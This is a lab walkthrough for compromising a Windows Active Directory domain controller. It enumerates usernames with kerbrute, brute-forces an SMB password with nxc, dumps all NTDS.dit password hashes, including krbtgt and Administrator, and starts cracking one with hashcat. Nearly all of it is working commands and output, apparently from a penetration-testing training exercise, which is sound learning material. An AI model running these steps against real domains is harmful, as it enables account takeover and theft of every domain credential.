## Attacking Active Directory and NTDS.dit

1. clone [username-anarchy](https://github.com/urbanadventurer/username-anarchy) from its github repo.

```
git clone https://github.com/urbanadventurer/username-anarchy.git
```

2. manually input the provided inlane employee names.

```
cat names.txt
```

output:
```
John Marston IT Director
Carol Johnson Financial Controller
Jennifer Stapleton Logistics Manager
```

3. use username-anarchy to convert the names into common username formats.

```
./username-anarchy -i ../names.txt > ../usernames.txt

cat ../usernames.txt
```

output:
```
john
johnmarston
john.marston
johnmars
johnm
j.marston
jmarston
mjohn
m.john
marstonj
marston
marston.j
marston.john
jm
carol
caroljohnson
carol.johnson
caroljoh
carojohn
carolj
c.johnson
cjohnson
jcarol
j.carol
johnsonc
johnson
johnson.c
johnson.carol
cj
jennifer
jenniferstapleton
jennifer.stapleton
jennstap
jennifers
j.stapleton
jstapleton
sjennifer
s.jennifer
stapletonj
stapleton
stapleton.j
stapleton.jennifer
js
```

4. clone [kerbrute](https://github.com/ropnop/kerbrute) from its github repo.

```
git clone https://github.com/ropnop/kerbrute
```

5. install golang.

```
sudo apt install golang-go -y
```

6. compile kerbrute.

```
cd kerbrute

make linux
```

7. make it executable.

```
cd dist

chmod +x kerbrute_linux_amd64
```

8. use nmap to find target domain.

```
sudo nmap $target_ip -sCV -T5
```

output:
```
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-27 20:55:43Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: ILF.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: ILF.local, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
```

domain: `ILF.local`

9. find a valid username using kerbrute.

```
./kerbrute_linux_amd64 userenum --dc $target_ip --domain ILF.local ../../usernames.txt
```

output:
```
2026/11/27 15:56:15 >  [+] VALID USERNAME:       jmarston@ILF.local
2026/11/27 15:56:16 >  [+] VALID USERNAME:       cjohnson@ILF.local
2026/11/27 15:56:16 >  [+] VALID USERNAME:       jstapleton@ILF.local
2026/11/27 15:56:16 >  Done! Tested 43 usernames (3 valid) in 0.795 seconds
```

they're using first initial + last name username formatting.

10. install social-engineering toolkit for `fasttrack.txt`.

```
sudo apt install set -y
```

11. launch a brute force attack with nxc.

```
nxc smb $target_ip -u jmarston -p /usr/share/wordlists/fasttrack.txt
```

output:
```
SMB         10.129.202.85   445    ILF-DC01         [+] ILF.local\jmarston:P@ssword! (Pwn3d!)
```

12. use nxc to dump the ntds file.

```
nxc smb $target_ip -u jmarston -p P@ssword! -M ntdsutil
```

output:
```
NTDSUTIL    10.129.202.85   445    ILF-DC01         [+] Dumping the NTDS, this could take a while so go grab a redbull...
NTDSUTIL    10.129.202.85   445    ILF-DC01         Administrator:500:aad3b435b51404eeaad3b435b51404ee:7796ee39fd3a9c3a1844556115ae1a54:::
NTDSUTIL    10.129.202.85   445    ILF-DC01         Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
NTDSUTIL    10.129.202.85   445    ILF-DC01         ILF-DC01$:1000:aad3b435b51404eeaad3b435b51404ee:cff2b4491f676f988fbea31e4ddb9ec3:::
NTDSUTIL    10.129.202.85   445    ILF-DC01         krbtgt:502:aad3b435b51404eeaad3b435b51404ee:cfa046b90861561034285ea9c3b4af2f:::
NTDSUTIL    10.129.202.85   445    ILF-DC01         ILF.local\jmarston:1103:aad3b435b51404eeaad3b435b51404ee:2b391dfc6690cc38547d74b8bd8a5b49:::                                                                                                                                            
NTDSUTIL    10.129.202.85   445    ILF-DC01         ILF.local\cjohnson:1104:aad3b435b51404eeaad3b435b51404ee:5fd4475a10d66f33b05e7c2f72712f93:::                                                                                                                                            
NTDSUTIL    10.129.202.85   445    ILF-DC01         ILF.local\jstapleton:1108:aad3b435b51404eeaad3b435b51404ee:92fd67fd2f49d0e83744aa82363f021b:::                                                                                                                                          
NTDSUTIL    10.129.202.85   445    ILF-DC01         ILF.local\gwaffle:1109:aad3b435b51404eeaad3b435b51404ee:07a0bf5de73a24cb8ca079c1dcd24c13:::                                                                                                                                             
NTDSUTIL    10.129.202.85   445    ILF-DC01         LAPTOP01$:1111:aad3b435b51404eeaad3b435b51404ee:be2abbcd5d72030f26740fb531f1d7c4:::
NTDSUTIL    10.129.202.85   445    ILF-DC01         [+] Dumped 9 NTDS hashes to /home/kali/.nxc/logs/ntds/ILF-DC01_10.129.202.85_2026-11-27_160652.ntds of which 7 were added to the database
NTDSUTIL    10.129.202.85   445    ILF-DC01         [*] To extract only enabled accounts from the output file, run the following command: 
NTDSUTIL    10.129.202.85   445    ILF-DC01         [*] grep -iv disabled /home/kali/.nxc/logs/ntds/ILF-DC01_10.129.202.85_2026-11-27_160652.ntds | cut -d ':' -f1
```

13. use hashcat to crack `jstapeton`'s nt hash.

```
sudo hashcat -m 1000 92fd67fd2f49d0e83744aa82363f021b /usr/share/wordlists/rockyou.txt
```